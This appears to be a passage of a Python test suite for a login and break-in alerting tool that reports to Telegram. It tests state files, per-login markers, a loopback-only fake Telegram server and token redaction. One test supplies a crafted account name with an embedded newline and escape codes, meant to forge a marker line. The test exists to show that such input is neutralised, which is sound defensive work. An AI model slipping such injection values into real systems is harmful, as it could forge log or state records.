        # and a notice that waits goes out whole after a restart, and says since when it waited
        t1 = self.lab.clock.t
        self.lab.notice("recon", RECON_TEXT, RECON_SHORT)
        self.lab.drain(s, 600, tick=30)
        s.save()
        self.lab.answers = []
        s = self.lab.sender()
        self.lab.drain(s, 3)
        self.assertEqual(self.lab.sent, ["auto_sec alert: lab-host\n" + RECON_TEXT + late(t1) + "\n\nNot sent earlier (Telegram "
                                         "could not be reached since %s): 1 alert(s)\n- %s" % (utc(t0), PLACE_SHORT)])

    def test_a_state_file_of_0_7_0_loads(self):
        t = self.lab.clock.t
        # every key auto-sec-detect 0.7.0 writes, and no other: an alert, a notice and a line that wait
        problem = ("auto_sec detection problem: lab-host\nThe checker that watches the watcher is not running: "
                   "auto-sec-check.timer is inactive.\nThis message repeats every hour until it is fixed.")
        old = {"day": {"alerts": 4, "quiet": 2, "by_root": 1, "hook": 6, "journal": 6, "hook_only": 0, "journal_only": 0,
                       "hook_failed": 0, "lost": 1, "late": 0},
               "day_from": t - 3600, "last_alive": t - 3600, "last_sent": t - 900, "last_event": t - 700, "last_hook": t - 700,
               "fail_since": t - 700, "fail_why": "URLError",
               "alerts": [{"t": t - 30, "family": "sshd", "svc": "sshd", "user": "root", "by": "", "tty": "ssh",
                           "rhost": "203.0.113.5", "method": "password", "keytype": "", "fp": "", "cmd": "", "hook": True,
                           "journal": True, "damaged": False, "odd": False, "door": "ssh", "gap": "", "ready": t - 30}],
               "notices": [{"kind": "text", "t": t - 60, "text": problem}],
               "unsent": {"count": 1, "since": t - 700, "lines": ["10:55 UTC root ssh from 203.0.113.9"], "flood": False},
               "said": {"checker_down": t - 60}, "started": t - 86400, "installed": t - 5 * 86400}
        self.assertTrue(mod.write_json(os.path.join(self.lab.state_dir, "state.json"), old))
        s = self.lab.sender()
        self.assertEqual(s.state["breakins"], [])
        self.assertEqual(s.state["day"], dict(old["day"], breakin=0, recon=0, bad_notice=0, cage=0))
        self.assertEqual(s.state["unsent"], dict(old["unsent"], flood_breakin=False, breakin=False))
        for key in ("day_from", "last_alive", "last_sent", "last_event", "last_hook", "fail_since", "fail_why", "alerts",
                    "notices", "said", "started", "installed"):
            self.assertEqual(s.state[key], old[key], key)
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)
        self.assertIn("root logged in over SSH with a PASSWORD", self.lab.sent[0])
        self.assertIn("Not sent earlier (Telegram could not be reached since %s): 1 alert(s)\n- 10:55 UTC root ssh from 203.0.113.9"
                      % utc(t - 700), self.lab.sent[0])
        self.assertEqual(self.lab.sent[1], problem)
        s.save()
        self.assertEqual(load(os.path.join(self.lab.state_dir, "state.json"))["breakins"], [])

    def test_odd_values_in_the_new_fields_of_the_state_file_do_not_stop_the_sender(self):
        with open(os.path.join(self.lab.state_dir, "state.json"), "w", encoding="utf-8") as fh:
            fh.write(ODD_STATE)
        s = self.lab.sender()
        self.assertEqual([(n["tag"], n["text"], n["short"], n["t"], "ready" in n) for n in s.state["breakins"]],
                         [("place", "A place changed.", "00:00 UTC A place changed.", 0.0, False),
                          ("recon", "A login looks around.?[31m", "one line?or two", 0.0, False),
                          ("info", "Learning is over.", "00:00 UTC Learning is over.", 0.0, False)])
        self.assertEqual(s.state["unsent"], {"count": 2, "since": 0, "lines": ["one"], "flood": False, "flood_breakin": False,
                                             "breakin": False})
        d = s.state["day"]
        self.assertEqual((d["breakin"], d["recon"], d["bad_notice"], d["alerts"]), (0, 0, 0, 3))
        self.assertEqual((s.state["last_alive"], s.state["last_sent"], s.state["fail_since"]), (0, 0, 0))
        self.lab.drain(s, 5)
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\nA place changed.\n\nNot sent earlier "
                                         "(Telegram could not be reached since never): 2 alert(s)\n- one",
                                         "auto_sec alert: lab-host\nA login looks around.?[31m",
                                         "auto_sec: lab-host\nLearning is over."])
        s.save()
        # a file nested so deep that it cannot be read at all: the sender starts empty, and works
        with open(os.path.join(self.lab.state_dir, "state.json"), "w", encoding="utf-8") as fh:
            fh.write('{"breakins": ' + "[" * 100000 + "]" * 100000 + "}")
        s = self.lab.sender()
        self.assertEqual((s.state["breakins"], s.state["alerts"]), ([], []))
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)
        self.lab.drain(s, 2)
        self.assertEqual(self.lab.sent[3:], ["auto_sec break-in alert: lab-host\n" + EXEC_TEXT])
        for value, want in ((float("nan"), 0), (float("inf"), 0), (-float("inf"), 0), (1e300, 0), (10 ** 400, 0), (True, 0),
                            ("5", 0), (None, 0), (5, 5), (1795000000.5, 1795000000.5), (-3, -3)):
            self.assertEqual(mod.num(value), want, repr(value)[:20])

    def test_the_daily_message_has_two_lines_about_break_in_alerts(self):
        s = self.lab.sender()
        self.lab.watcher(self.lab.clock.t, status=WATCH_OK)
        for tag, text, short in (("exec", EXEC_TEXT, EXEC_SHORT), ("place", PLACE_TEXT, PLACE_SHORT),
                                 ("recon", RECON_TEXT, RECON_SHORT), ("info", INFO_TEXT, INFO_SHORT)):
            self.lab.notice(tag, text, short)
        self.lab.drain(s, 6)
        lines = self.alive(s)
        i = lines.index("- events from the login hook: 0; logins in the journal: 0")       # after the lines about logins
        self.assertEqual(lines[i + 1:], ["- break-in watch: learning until 2026-12-06 09:12 UTC (213 programs of 41 services known)",
                                         "- break-in alerts: 2; logins that looked around: 1",
                                         "- waiting in the queue now: 0"])
        self.assertEqual((s.state["day"]["breakin"], s.state["day"]["recon"]), (0, 0))      # a new day
        # the watcher says what is wrong with itself
        self.lab.watcher(self.lab.clock.t, status={"line": "break-in alerts: on since 2026-12-06 (430 programs of 44 services known)",
                                                   "problems": ["3 file systems cannot be watched", "the kernel lost events"]})
        self.assertIn("- break-in watch: on since 2026-12-06 (430 programs of 44 services known) "
                      "(2 problem(s): 3 file systems cannot be watched)", self.alive(s))
        # its status file cannot be used, or is not there yet
        self.lab.watcher(self.lab.clock.t, raw=b"{ not JSON")
        self.assertIn("- break-in watch: running, but its status cannot be read", self.alive(s))
        os.unlink(os.path.join(self.lab.root, "var/lib/auto-sec/breakin/status.json"))
        self.assertIn("- break-in watch: running", self.alive(s))
        # it stopped answering 5 minutes ago: the message says so, not what the watcher wrote last
        self.lab.watcher(self.lab.clock.t - 300, status=WATCH_OK)
        stopped = self.lab.clock.t - 300
        lines = self.alive(s)
        self.assertIn("- break-in watch: it has NOT answered since %s" % utc(stopped), lines)
        self.assertIn("- break-in alerts: 0; logins that looked around: 0", lines)
        self.assertFalse([ln for ln in lines if "learning until" in ln])
        os.unlink(os.path.join(self.lab.root, "var/lib/auto-sec/breakin/watch.alive"))
        self.assertIn("- break-in watch: it has NOT answered since it was installed", self.alive(s))


class TestMarks(Base):
    """The login markers the sender leaves for the break-in watcher: /var/lib/auto-sec/detect/logins/<pid>."""
    lab_args = {"breakin": "true"}

    def ssh(self, pid, user="root", method="password", fp="", rhost="203.0.113.5"):
        self.lab.hook("sshd", user, pid, rhost=rhost)
        self.lab.journal("accepted", pid, svc="sshd", user=user, method=method, rhost=rhost, keytype="ED25519" if fp else "", fp=fp)

    def test_a_quiet_login_writes_q_and_a_login_that_alerts_writes_l(self):
        s = self.lab.sender()
        t = int(self.lab.clock.t)
        self.ssh("4110", method="publickey", fp=QUIET_FP)               # root with the quiet key
        self.ssh("4111", method="publickey", fp=OTHER_FP)               # root with another key
        self.ssh("4112")                                                # root with a password
        self.ssh("4113", user="auditor")                                # a quiet account
        self.ssh("4114", user="deploy")                                 # any other account
        self.lab.step(s)
        self.assertEqual(self.lab.markers(), ["4110", "4111", "4112", "4113", "4114"])      # and no half-written file
        self.assertEqual([self.lab.marker(p) for p in (4110, 4111, 4112, 4113, 4114)],
                         ["q %d root\n" % t, "l %d root\n" % t, "l %d root\n" % t, "q %d auditor\n" % t, "l %d deploy\n" % t])
        self.assertEqual(os.stat(self.lab.marks_dir).st_mode & 0o7777, 0o700)
        self.assertEqual(os.stat(os.path.join(self.lab.marks_dir, "4110")).st_mode & 0o7777, 0o600)
        # the markers change nothing about the alerts
        self.assertEqual((s.state["day"]["quiet"], s.state["day"]["alerts"], len(self.lab.sent)), (2, 3, 1))
        self.assertIn("(3 logins)", self.lab.sent[0])

    def test_a_console_login_writes_l(self):
        s = self.lab.sender()
        t = int(self.lab.clock.t)
        self.lab.hook("login", "root", "281", tty="/dev/tty1")
        self.lab.journal("login_line", "281", svc="login", user="root", tty="/dev/tty1")
        self.lab.hook("login", "auditor", "282", tty="/dev/ttyS0")      # a quiet account is not quiet on the console
        self.lab.journal("pam_open", "282", svc="login", user="auditor", ruser="LOGIN", byuid="0")
        self.lab.drain(s, 2)
        self.assertEqual((self.lab.marker(281), self.lab.marker(282)), ("l %d root\n" % t, "l %d auditor\n" % t))
        self.assertEqual(self.lab.markers(), ["281", "282"])

    def test_su_sudo_webmin_and_a_door_nobody_knows_write_none(self):
        s = self.lab.sender()
        self.lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")            # su: an alert
        self.lab.journal("pam_open", "5200", svc="su", user="root", ruser="deploy", byuid="1000")
        self.lab.hook("su-l", "postgres", "5201", ruser="root", ruid="0")                        # su by root: not a login
        self.lab.journal("pam_open", "5201", svc="su-l", user="postgres", ruser="root", byuid="0")
        self.lab.hook("su", "auditor", "5202", ruser="deploy", tty="pts/1", ruid="1000")         # su to a quiet account
        self.lab.journal("pam_open", "5202", svc="su", user="auditor", ruser="deploy", byuid="1000")
        self.lab.journal("sudo_cmd", "5310", svc="sudo", ruser="deploy", user="root", tty="pts/0", cmd="/bin/bash")
        self.lab.hook("sudo-i", "root", "5311", ruser="deploy", tty="/dev/pts/2", ruid="0")
        self.lab.journal("sudo_cmd", "5311", svc="sudo", ruser="deploy", user="root", tty="pts/2", cmd="/bin/bash")
        self.lab.hook("webmin", "root", "6400", tty="10000", rhost="198.51.100.7")
        self.lab.journal("web_login", "6401", svc="webmin", user="root", rhost="198.51.100.7")
        self.lab.hook("cockpit", "root", "7000", rhost="198.51.100.7")
        self.lab.drain(s, 3)
        self.assertEqual((s.state["day"]["alerts"], s.state["day"]["by_root"], s.state["day"]["quiet"]), (5, 1, 1))
        self.assertIsNone(self.lab.markers())                           # not even the folder

    def test_a_login_without_a_usable_process_id_gets_none(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "", rhost="203.0.113.5")          # the hook could not read it: joined by account and address
        self.lab.hook("sshd", "root", "0", rhost="203.0.113.6")         # no process has this number
        self.lab.hook("login", "root", "4194304", tty="/dev/tty1")      # nor this one: process ids end below it
        self.lab.hook("sshd", "root", "4194303", rhost="203.0.113.7")   # the largest there can be
        self.lab.drain(s, 3)
        self.assertEqual(s.state["day"]["alerts"], 4)
        self.assertEqual(self.lab.markers(), ["4194303"])

    def test_sshds_late_line_turns_the_marker_to_what_is_known_then(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4141", rhost="198.51.100.7")
        self.lab.hook("sshd", "root", "4142", rhost="203.0.113.5")
        self.lab.drain(s, 2.5)
        self.assertEqual(len(self.lab.sent), 1)                         # sshd's line did not come: both logins alert
        self.assertEqual((self.lab.marker(4141)[0], self.lab.marker(4142)[0]), ("l", "l"))
        self.lab.journal("accepted", "4141", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP)
        self.lab.journal("accepted", "4142", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.drain(s, 4)
        self.assertEqual(self.lab.marker(4141)[0], "q")                 # it was the quiet key after all
        self.assertEqual(self.lab.marker(4142)[0], "l")
        self.assertEqual(len(self.lab.sent), 2)
        self.assertIn("More on the SSH login of root", self.lab.sent[1])
        self.assertEqual(self.lab.markers(), ["4141", "4142"])

    def test_the_journal_reader_alone_is_enough_for_a_marker(self):
        self.lab.write_conf("auditor", QUIET_FP, "false", "")           # no login hook: journal reader only
        s = self.lab.sender()
        t = int(self.lab.clock.t)
        self.lab.journal("accepted", "4170", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP)
        self.lab.journal("accepted", "4171", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertEqual((self.lab.marker(4170), self.lab.marker(4171)), ("q %d root\n" % t, "l %d root\n" % t))

    def test_a_stop_writes_the_marker_of_a_login_that_still_waited(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4160", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertIsNone(self.lab.marker(4160))                        # it still waits for sshd's own line
        s.shutdown()                                                    # the service is stopped at this moment
        self.assertEqual(self.lab.marker(4160)[0], "l")

    def test_a_marker_does_not_speak_for_the_next_login_with_the_same_process_id(self):
        s = self.lab.sender()
        self.ssh("4110", method="publickey", fp=QUIET_FP)               # a quiet login
        self.lab.step(s)
        self.assertEqual(self.lab.marker(4110)[0], "q")
        self.lab.drain(s, 200)
        # Long after it ended the kernel gives the same number to another login. Its first event is here,
        # sshd's own line is not: while the sender still waits, the old "q" must not be there for the watcher to read.
        self.lab.hook("sshd", "root", "4110", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertEqual((self.lab.marker(4110), self.lab.markers()), (None, []))
        self.lab.drain(s, 2.5)
        self.assertEqual(self.lab.marker(4110)[0], "l")
        self.lab.hook("sshd", "root", "4110", rhost="203.0.113.6")      # and again, a few seconds later
        self.lab.step(s)
        self.assertIsNone(self.lab.marker(4110))
        self.lab.drain(s, 2.5)
        self.assertEqual((self.lab.marker(4110)[0], s.state["day"]["alerts"], s.state["day"]["quiet"]), ("l", 2, 1))

    def test_an_odd_account_name_cannot_shape_the_marker(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "ro ot\nq 1 root\x1b[0m" + "x" * 300, "4150", rhost="203.0.113.5")
        self.lab.hook("sshd", "", "4151", rhost="203.0.113.5")
        self.lab.drain(s, 3)
        for pid in (4150, 4151):
            text = self.lab.marker(pid)
            self.assertTrue(text.endswith("\n") and text.count("\n") == 1, text)
            kind, when, user = text[:-1].split(" ")                     # three words, whatever the account was called
            self.assertEqual((kind, when), ("l", str(int(self.lab.clock.t - 3))))
            self.assertTrue(0 < len(user) <= 64 and all(32 < ord(c) < 127 for c in user), user)
        self.assertEqual(self.lab.marker(4151), "l %d ?\n" % int(self.lab.clock.t - 3))

    def test_old_markers_of_ended_logins_go_at_most_once_a_minute(self):
        s = self.lab.sender()
        for pid in ("4201", "4202", "4203", "4204"):
            self.ssh(pid)
        self.lab.step(s)
        now = self.lab.clock.t
        for name, days in (("4201", 3), ("4202", 3), ("4203", 1), ("4204", 0), ("notes.txt", 3), ("0.new", 3)):
            p = os.path.join(self.lab.marks_dir, name)
            open(p, "a").close()
            os.utime(p, (now - days * 86400, now - days * 86400))
        os.makedirs(os.path.join(self.lab.root, "proc/4202"))           # this login's process still runs
        self.lab.step(s, 30)
        self.assertEqual(self.lab.markers(), ["0.new", "4201", "4202", "4203", "4204", "notes.txt"])    # not yet
        self.lab.step(s, 31)
        # 4201: older than 2 days and its process is gone. 4202: as old, but the session is still open. 4203: ended, not
        # 2 days old. A half-written marker that was left behind goes too; a file that is no marker is not the sender's.
        self.assertEqual(self.lab.markers(), ["4202", "4203", "4204", "notes.txt"])
        os.rmdir(os.path.join(self.lab.root, "proc/4202"))              # the session ends
        self.lab.step(s, 59)
        self.assertEqual(self.lab.markers(), ["4202", "4203", "4204", "notes.txt"])
        self.lab.step(s, 2)
        self.assertEqual(self.lab.markers(), ["4203", "4204", "notes.txt"])

    def test_never_more_than_2000_markers(self):
        s = self.lab.sender()
        now = self.lab.clock.t
        os.mkdir(self.lab.marks_dir, 0o700)
        for i in range(mod.MARKS_MAX + 100):                            # a flood of logins left more than the sender keeps
            p = os.path.join(self.lab.marks_dir, str(10000 + i))
            with open(p, "w") as fh:
                fh.write("l %d root\n" % now)
            os.utime(p, (now - 5000 + i, now - 5000 + i))               # the lowest numbers are the oldest
        os.makedirs(os.path.join(self.lab.root, "proc/10000"))          # the oldest of all still has its process
        self.ssh("4301")
        self.lab.step(s)
        names = self.lab.markers()
        self.assertEqual(len(names), mod.MARKS_MAX * 3 // 4 + 1)        # room again for the next logins
        self.assertIn("4301", names)                                    # the new login has its marker
        self.assertIn("10000", names)                                   # a login whose process still runs keeps its own
        self.assertNotIn("10001", names)                                # the oldest of the others went first ...
        self.assertIn(str(10000 + mod.MARKS_MAX + 99), names)           # ... and the newest stayed
        most = 0
        for pid in range(20000, 20000 + mod.MARKS_MAX):                 # 2000 more logins, one after the other
            s.mark(("sshd", pid), {"t": now, "user": "root"}, False)
            if pid % 50 == 0 or s.marks >= mod.MARKS_MAX:
                most = max(most, len(os.listdir(self.lab.marks_dir)))
        self.assertEqual(most, mod.MARKS_MAX)
        self.assertEqual(mod.MARKS_MAX, 2000)

    def test_a_marker_that_cannot_be_written_does_not_stop_the_alert(self):
        with open(self.lab.marks_dir, "w") as fh:                       # something else is where the folder should be
            fh.write("not a folder\n")
        said, real = [], mod.log
        mod.log = said.append
        try:
            s = self.lab.sender()
            self.ssh("4101")
            self.lab.drain(s, 61)
            self.ssh("4102")
            self.lab.drain(s, 3)
        finally:
            mod.log = real
        self.assertEqual(len(self.lab.sent), 2)                         # both alerts went out
        self.assertIn("root logged in over SSH with a PASSWORD", self.lab.sent[0])
        # the journal is told once, not at every login
        self.assertEqual(said, ["cannot write a login marker for the break-in watcher (FileExistsError)"])
        with open(self.lab.marks_dir) as fh:
            self.assertEqual(fh.read(), "not a folder\n")


class TestBreakinOff(Base):
    """Without `breakin = true` in detect.conf (the default, and every install of 0.7) nothing of 0.8 shows."""

    def test_the_setting(self):
        self.assertFalse(mod.load_conf()["breakin"])                    # a settings file of 0.7: no such key
        for word, want in (("true", True), ("True", True), ("false", False), ("yes", False), ("1", False), ("on", False)):
            self.lab.write_conf("auditor", QUIET_FP, "true", "", breakin=word)
            self.assertEqual(mod.load_conf()["breakin"], want, word)

    def test_no_marker_is_written(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4110", rhost="198.51.100.7")
        self.lab.journal("accepted", "4110", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP)
        self.lab.hook("sshd", "root", "4112", rhost="203.0.113.5")
        self.lab.journal("accepted", "4112", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.hook("login", "root", "281", tty="/dev/tty1")
        self.lab.journal("login_line", "281", svc="login", user="root", tty="/dev/tty1")
        self.lab.hook("sshd", "root", "4141", rhost="198.51.100.7")     # and one whose sshd line comes late
        self.lab.drain(s, 3)
        self.lab.journal("accepted", "4141", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP)
        self.lab.drain(s, 65)
        s.shutdown()
        self.assertEqual((s.state["day"]["quiet"], s.state["day"]["alerts"]), (1, 3))
        self.assertEqual(os.listdir(self.lab.state_dir), ["state.json"])        # no folder for markers, nothing else

    def test_the_daily_message_is_the_one_of_0_7(self):
        s = self.lab.sender()
        self.lab.watcher(self.lab.clock.t, status={"line": "break-in alerts: on", "problems": ["something"]})   # even with these there
        self.assertEqual(mod.main(["--root", self.lab.root, "alive"]), 0)
        mod.ROOT = self.lab.root
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        lines = self.lab.sent[0].split("\n")
        self.assertTrue(lines[2].startswith("Since 20"), lines[2])
        self.assertEqual(lines[:2] + lines[3:], [
            "auto_sec alive: lab-host", "Detection is running: login hook and journal reader.",
            "- logins that sent an alert: 0", "- quiet logins: 0", "- su and sudo started by root (not counted as logins): 0",
            "- events from the login hook: 0; logins in the journal: 0", "- waiting in the queue now: 0"])

    def test_the_watcher_is_not_asked_about(self):
        for name in ("sender.alive", "watch.alive"):
            open(os.path.join(self.lab.state_dir, name), "a").close()
        with open(os.path.join(self.lab.root, "stub/states"), "w") as fh:
            fh.write("auto-sec-breakin-watch.service inactive\n")       # not running, no heartbeat, no folder
        found, _st, _count = mod.health(mod.load_conf(), time.time())
        self.assertEqual(found, [])
        self.lab.write_conf("auditor", QUIET_FP, "true", "", breakin="true")
        found, _st, _count = mod.health(mod.load_conf(), time.time())
        self.assertEqual([code for code, _text in found], ["unit:auto-sec-breakin-watch.service", "beat:breakin"])

    def test_a_break_in_notice_that_still_comes_is_sent(self):
        # for example one that was on its way when break-in alerts were taken out again
        s = self.lab.sender()
        self.lab.notice("place", PLACE_TEXT, PLACE_SHORT)
        self.lab.step(s)
        self.assertEqual(self.lab.sent, ["auto_sec break-in alert: lab-host\n" + PLACE_TEXT])


class Sink:
    """tests/detection/fake_telegram.py as a child process."""

    def __init__(self):
        self.dir = tempfile.mkdtemp(prefix="detect-sink.")
        self.proc = subprocess.Popen([sys.executable, "-I", FAKE, "--dir", self.dir])
        deadline = time.time() + 10
        self.port = 0
        while time.time() < deadline and not self.port:
            try:
                with open(os.path.join(self.dir, "port")) as fh:
                    self.port = int(fh.read().strip() or 0)
            except (OSError, ValueError):
                time.sleep(0.05)
        assert self.port, "the fake Telegram did not start"
        self.api = "http://127.0.0.1:%d" % self.port

    def mode(self, text):
        with open(os.path.join(self.dir, "mode"), "w") as fh:
            fh.write(text + "\n")

    def messages(self):
        with open(os.path.join(self.dir, "messages"), encoding="utf-8") as fh:
            return [json.loads(x) for x in fh if x.strip()]

    def requests(self):
        with open(os.path.join(self.dir, "requests")) as fh:
            return [x.split()[1] for x in fh if x.strip()]

    def wait(self, n, seconds=15):
        deadline = time.time() + seconds
        while time.time() < deadline:
            if len(self.messages()) >= n:
                return True
            time.sleep(0.1)
        return False

    def close(self):
        self.proc.terminate()
        self.proc.wait(timeout=10)
        shutil.rmtree(self.dir, ignore_errors=True)


class WithSink(Base):
    def setUp(self):
        super().setUp()
        self.sink = Sink()
        self.addCleanup(self.sink.close)
        self.lab.write_conf("auditor", QUIET_FP, "true", self.sink.api)

    def run_cmd(self, *args, timeout=60):
        return subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root] + list(args),
                              capture_output=True, text=True, timeout=timeout)

    def states(self, text):
        with open(os.path.join(self.lab.root, "stub/states"), "w") as fh:
            fh.write(text)

    def beats(self, age=0):
        for name in ("sender.alive", "watch.alive"):
            p = os.path.join(self.lab.state_dir, name)
            open(p, "a").close()
            os.utime(p, (time.time() - age, time.time() - age))


class TestTelegram(WithSink):
    def test_send_and_answers(self):
        conf = mod.load_conf()
        self.assertTrue(conf["test_mode"])
        ok, mid = mod.tg_send(conf, "hello from the lab")
        self.assertTrue(ok)
        self.assertEqual(mid, 1)
        self.assertEqual(self.sink.messages()[0]["text"], "hello from the lab")
        self.assertEqual(self.sink.messages()[0]["chat_id"], "-100123")
        self.sink.mode("429 17 1")
        self.assertEqual(mod.tg_send(conf, "x"), (False, {"error": "HTTP 429", "retry": 17}))
        self.sink.mode("500 1")
        self.assertEqual(mod.tg_send(conf, "x"), (False, {"error": "HTTP 500", "retry": 0}))
        self.assertTrue(mod.tg_send(conf, "again")[0])

    def test_every_call_has_a_time_limit(self):
        conf = mod.load_conf()
        self.sink.mode("hang 6 1")
        old = mod.HTTP_TIMEOUT
        mod.HTTP_TIMEOUT = 1
        try:
            t0 = time.time()
            ok, info = mod.tg_send(conf, "x")
        finally:
            mod.HTTP_TIMEOUT = old
        self.assertFalse(ok)
        self.assertLess(time.time() - t0, 4)
        self.assertNotIn(TOKEN, json.dumps(info))

    def test_wrong_token_and_no_token_in_any_output(self):
        self.lab.write_conf("auditor", QUIET_FP, "true", self.sink.api, token="87654321:another-token-that-is-wrong-0000")
        r = self.run_cmd("test")
        self.assertEqual(r.returncode, 1)
        out = json.loads(r.stdout)
        self.assertEqual((out["ok"], out["error"]), (False, "HTTP 401"))
        self.assertNotIn("87654321", r.stdout + r.stderr)

    def test_an_error_while_the_request_is_built_cannot_show_the_token(self):
        conf = mod.load_conf()
        real = mod.urllib.request.Request

        def boom(url, *_args, **_kwargs):
            raise ValueError("unknown url type: %r" % url)      # urllib's own message names the address
        mod.urllib.request.Request = boom
        try:
            ok, info = mod.tg_send(conf, "x")                   # must not raise: a traceback would show the token
        finally:
            mod.urllib.request.Request = real
        self.assertEqual((ok, info), (False, {"error": "ValueError", "retry": 0}))

    def test_only_a_loopback_address_is_taken(self):
        for api in ("http://198.51.100.9:8080", "https://example.org", "http://127.0.0.1.example.org:80", "http://localhost:80"):
            self.lab.write_conf("auditor", QUIET_FP, "true", api)
            conf = mod.load_conf()
            self.assertFalse(conf["test_mode"])
            self.assertIn("api_base is not a loopback address", conf["bad"])
            self.assertEqual(mod.tg_send(conf, "x")[0], False)
        self.assertEqual(self.sink.requests(), [])

    def test_test_message(self):
        r = self.run_cmd("test")
        self.assertEqual(r.returncode, 0, r.stderr)
        out = json.loads(r.stdout)
        self.assertTrue(out["ok"] and out["test_mode"])
        self.assertRegex(out["id"], r"^[0-9a-f]{8}$")
        self.assertIn("auto_sec test %s: alerts from lab-host reach this chat." % out["id"], self.sink.messages()[0]["text"])

    def test_missing_settings(self):
        self.lab.write_conf("auditor", QUIET_FP, "true", self.sink.api, token="CHANGE_ME")
        r = self.run_cmd("test")
        self.assertEqual(r.returncode, 1)
        self.assertEqual(json.loads(r.stdout)["error"], "not configured")
        os.unlink(os.path.join(self.lab.root, "etc/auto-sec/detect.conf"))
        r = self.run_cmd("status", "--json")
        self.assertEqual(json.loads(r.stdout)["verdict"], "absent")
        self.assertEqual(self.run_cmd("check").returncode, 2)


class TestEndToEnd(WithSink):
    def test_the_real_sender_and_the_real_hook(self):
        hook = os.path.join(self.lab.root, "hook")
        with open(os.path.join(REPO, "roles/08-detection/files/auto-sec-login-hook")) as fh:
            body = fh.read().replace("Q=/var/spool/auto-sec/events", "Q=" + self.lab.queue)
        with open(hook, "w") as fh:
            fh.write(body)
        os.chmod(hook, 0o755)
        p = subprocess.Popen([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "send"], stderr=subprocess.DEVNULL)
        try:
            t0 = time.time()
            env = {"PAM_TYPE": "open_session", "PAM_SERVICE": "login", "PAM_USER": "root", "PAM_TTY": "/dev/ttyS0"}
            self.assertEqual(subprocess.run([hook], env=env, timeout=10).returncode, 0)
            self.assertTrue(self.sink.wait(1, 10))
            took = time.time() - t0
            msg = self.sink.messages()[0]["text"]
            self.assertIn("root logged in on the console (/dev/ttyS0)", msg)
            self.assertLess(took, 3.0, "hook to message took %.1f s" % took)
            # a burst while Telegram says "too many requests"
            self.sink.mode("429 2 2")
            for i in range(4):
                env = {"PAM_TYPE": "open_session", "PAM_SERVICE": "login", "PAM_USER": "root", "PAM_TTY": "/dev/tty%d" % i}
                subprocess.run([hook], env=env, timeout=10)
            self.assertTrue(self.sink.wait(2, 20))
            time.sleep(2.5)
            msgs = self.sink.messages()
            self.assertEqual(len(msgs), 2, [m["text"][:60] for m in msgs])
            self.assertIn("(4 logins)", msgs[1]["text"])
            self.assertEqual(self.sink.requests().count("429"), 2)
            self.assertTrue(os.path.exists(os.path.join(self.lab.state_dir, "sender.alive")))
        finally:
            p.send_signal(signal.SIGTERM)
            self.assertEqual(p.wait(timeout=10), 0)
        st = load(os.path.join(self.lab.state_dir, "state.json"))
        self.assertEqual(st["day"]["alerts"], 5)
        self.assertTrue(st["installed"])

    def test_the_real_sender_with_break_in_alerts_on(self):
        self.lab.write_conf("auditor", QUIET_FP, "true", self.sink.api, breakin="true")
        hook = os.path.join(self.lab.root, "hook")
        with open(os.path.join(REPO, "roles/08-detection/files/auto-sec-login-hook")) as fh:
            body = fh.read().replace("Q=/var/spool/auto-sec/events", "Q=" + self.lab.queue)
        with open(hook, "w") as fh:
            fh.write(body)
        os.chmod(hook, 0o755)
        p = subprocess.Popen([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "send"], stderr=subprocess.DEVNULL)
        try:
            self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)      # what the break-in watcher puts into the queue
            self.assertTrue(self.sink.wait(1, 10))
            self.assertEqual(self.sink.messages()[0]["text"], "auto_sec break-in alert: lab-host\n" + EXEC_TEXT)
            env = {"PAM_TYPE": "open_session", "PAM_SERVICE": "login", "PAM_USER": "root", "PAM_TTY": "/dev/ttyS0"}
            self.assertEqual(subprocess.run([hook], env=env, timeout=10).returncode, 0)
            self.assertTrue(self.sink.wait(2, 10))
            self.assertIn("root logged in on the console (/dev/ttyS0)", self.sink.messages()[1]["text"])
            # The hook names the program that started it: here this test. The marker is filed under that process id.
            self.assertRegex(self.lab.marker(os.getpid()) or "", r"^l [0-9]{10} root\n$")
            self.assertEqual(self.lab.markers(), [str(os.getpid())])
        finally:
            p.send_signal(signal.SIGTERM)
            self.assertEqual(p.wait(timeout=10), 0)
        st = load(os.path.join(self.lab.state_dir, "state.json"))
        self.assertEqual((st["day"]["breakin"], st["day"]["alerts"], st["breakins"]), (1, 1, []))


class TestChecker(WithSink):
    def test_all_well_sends_nothing(self):
        self.beats()
        r = self.run_cmd("check")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.sink.messages(), [])
        self.assertTrue(load(os.path.join(self.lab.state_dir, "check.json"))["last_run"])

    def test_problem_once_then_hourly_then_working_again(self):
        self.beats()
        self.states("auto-sec-alert.service inactive\n")
        self.run_cmd("check")
        msgs = self.sink.messages()
        self.assertEqual(len(msgs), 1)
        self.assertIn("auto_sec detection problem: lab-host", msgs[0]["text"])
        self.assertIn("the sender is not running (auto-sec-alert.service: inactive)", msgs[0]["text"])
        self.assertIn("repeats every hour", msgs[0]["text"])
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 1)        # five minutes later: not again
        path = os.path.join(self.lab.state_dir, "check.json")
        rec = load(path)
        rec["said"] -= 3601
        mod.write_json(path, rec)
        self.run_cmd("check")
